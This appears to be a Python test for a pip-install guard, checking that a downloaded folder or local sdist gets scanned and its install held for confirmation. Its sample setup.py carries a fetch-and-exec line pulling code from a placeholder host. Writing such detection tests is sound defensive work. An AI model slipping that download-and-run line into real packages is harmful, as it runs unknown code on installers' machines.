"""A downloaded folder is scanned like the same code packed as an sdist; the project's own folder is not; a held local
archive is asked about once (run: python3 tests/test_local_folder.py). The samples are never run."""
import io
import sys
import tarfile
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "guard"))
import _offline  # noqa: E402,F401
import guard_core  # noqa: E402

SETUP = ("import urllib.request\nfrom setuptools import setup\n"
         "exec(urllib.request.urlopen('http://example.invalid/x.py').read())\n"
         "setup(name='dlpkg', version='0.1', py_modules=[])\n")

with tempfile.TemporaryDirectory() as d:
    proj = Path(d)
    pkg = proj / "dlpkg-0.1"
    pkg.mkdir()
    (pkg / "setup.py").write_text(SETUP)
    (pkg / "PKG-INFO").write_text("Metadata-Version: 2.1\nName: dlpkg\nVersion: 0.1\n")
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        t.add(pkg, arcname="dlpkg-0.1")
    (proj / "dlpkg-0.1.tar.gz").write_bytes(buf.getvalue())

    packed = guard_core.check_command("pip install ./dlpkg-0.1.tar.gz", str(proj))
    folder = guard_core.check_command("pip install ./dlpkg-0.1", str(proj))
    cd = guard_core.check_command("cd dlpkg-0.1 && pip install .", str(proj))
    # download-and-run at install: a REVIEW with its evidence (a behavior never blocks), asked in user mode
    assert packed.action == "confirm" and "download_exec@install" in packed.reason, (packed.action, packed.reason[:300])
    assert folder.action == "confirm" and "download_exec" in folder.reason, (folder.action, folder.reason[:300])
    assert cd.action == "confirm" and "download_exec" in cd.reason, (cd.action, cd.reason[:300])
    # one hold per local archive: no second "(name omitted)" record for its unknown dependencies
    assert "name omitted" not in packed.reason and "with without" not in packed.reason, packed.reason[:600]
    assert "If approved" in packed.reason, packed.reason[:600]                     # asked, not refused
    # the project's own folder: the person's code, not scanned (its unreadable setup.py dependencies are still asked)
    own = guard_core.check_command("pip install .", str(pkg))
    assert "download_exec" not in own.reason, (own.action, own.reason[:300])
print("local folders: all cases passed")
